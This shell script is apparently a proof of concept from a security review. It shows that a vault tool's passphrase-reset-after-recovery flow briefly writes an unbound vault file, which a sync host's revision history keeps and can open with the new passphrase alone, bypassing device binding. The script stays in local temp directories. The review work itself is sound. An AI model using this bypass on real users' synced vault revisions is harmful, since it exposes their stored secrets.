#!/bin/sh
# Throwaway PoC (round 4, Claude), R4-C-01: the Mac app's "set a new passphrase
# after a recovery-key unlock, then bind again" flow writes an UNBOUND vault.json
# under the NEW passphrase first, and binds only in a second rewrite. A host that
# keeps revision history (threat A) keeps the unbound copy, which opens with the
# new passphrase alone. Reproduces the exact helper sequence of
# AppModel.setPassphraseAfterRecovery (passwd --unbind) + bindToThisMac (bind).
# Build first: go build -tags ndes_testkdf -o "$TMPDIR/r4c/ndes" ./cmd/ndes
set -eu
NDES=${NDES:-$TMPDIR/r4c/ndes}
W=$(mktemp -d "$TMPDIR/r4c-poc.XXXXXX"); V=$W/vault
P1='correct horse battery staple one'; P2='a brand new passphrase for this mac'
S1=$(head -c32 /dev/urandom | base64); S2=$(head -c32 /dev/urandom | base64)
j() { sed -n "s/.*\"$1\":\"\([^\"]*\)\".*/\1/p" | head -1; }

printf '%s\n%s\n' "$P1" "$P1" | "$NDES" init "$V" --passphrase-stdin --allow-weak-passphrase >"$W/init.out" 2>&1
RK=$(printf '%s\n' "$P1" | "$NDES" recovery-key --vault="$V" --passphrase-stdin)
printf '%s\n%s\n%s\n' "$S1" "$P1" "$RK" | "$NDES" bind --json --device-secret-stdin --vault="$V" --passphrase-stdin >/dev/null
echo "1. bound on old Mac:"; grep -c '"bind"' "$V/vault.json" | sed 's/^/   bind lines in vault.json: /'

# New Mac (no S1): recovery-key unlock, as AppModel.unlock(recoveryKey:)
PIN=$(printf '%s\n' "$RK" | "$NDES" recovery-key --json --vault-key-stdin --vault="$V" | j config_sha256)
# setPassphraseAfterRecovery: oldKID set, no local secret -> passwd --unbind
PIN2=$(printf '%s\n%s\n' "$RK" "$P2" | "$NDES" passwd --json --vault-key-stdin --allow-weak-passphrase \
       --expect-config-sha256="$PIN" --unbind --vault="$V" | j config_sha256)
cp "$V/vault.json" "$W/host-revision.json"   # what the sync host now holds as a revision
echo "2. after passwd --unbind (intermediate):"; grep -c '"bind"' "$W/host-revision.json" | sed 's/^/   bind lines: /' || true
# bindAgain (default true) -> bindToThisMac with a new secret S2
printf '%s\n%s\n%s\n' "$S2" "$RK" "$P2" | "$NDES" bind --json --device-secret-stdin --vault-key-stdin \
       --expect-config-sha256="$PIN2" --vault="$V" >/dev/null
echo "3. final vault.json bound again:"; grep -c '"bind"' "$V/vault.json" | sed 's/^/   bind lines: /'

# Host attack: the intermediate revision + the new passphrase, no device secret.
mkdir "$W/stolen"; cp -R "$V/state" "$W/stolen/"; mkdir "$W/stolen/objects"; cp "$W/host-revision.json" "$W/stolen/vault.json"
if printf '%s\n' "$P2" | "$NDES" recovery-key --vault="$W/stolen" --passphrase-stdin >/dev/null 2>&1; then
  echo "4. RESULT: host's revision opens with the NEW passphrase and NO device key -> binding bypassed"
else
  echo "4. RESULT: revision did not open"
fi
rm -rf "$W"
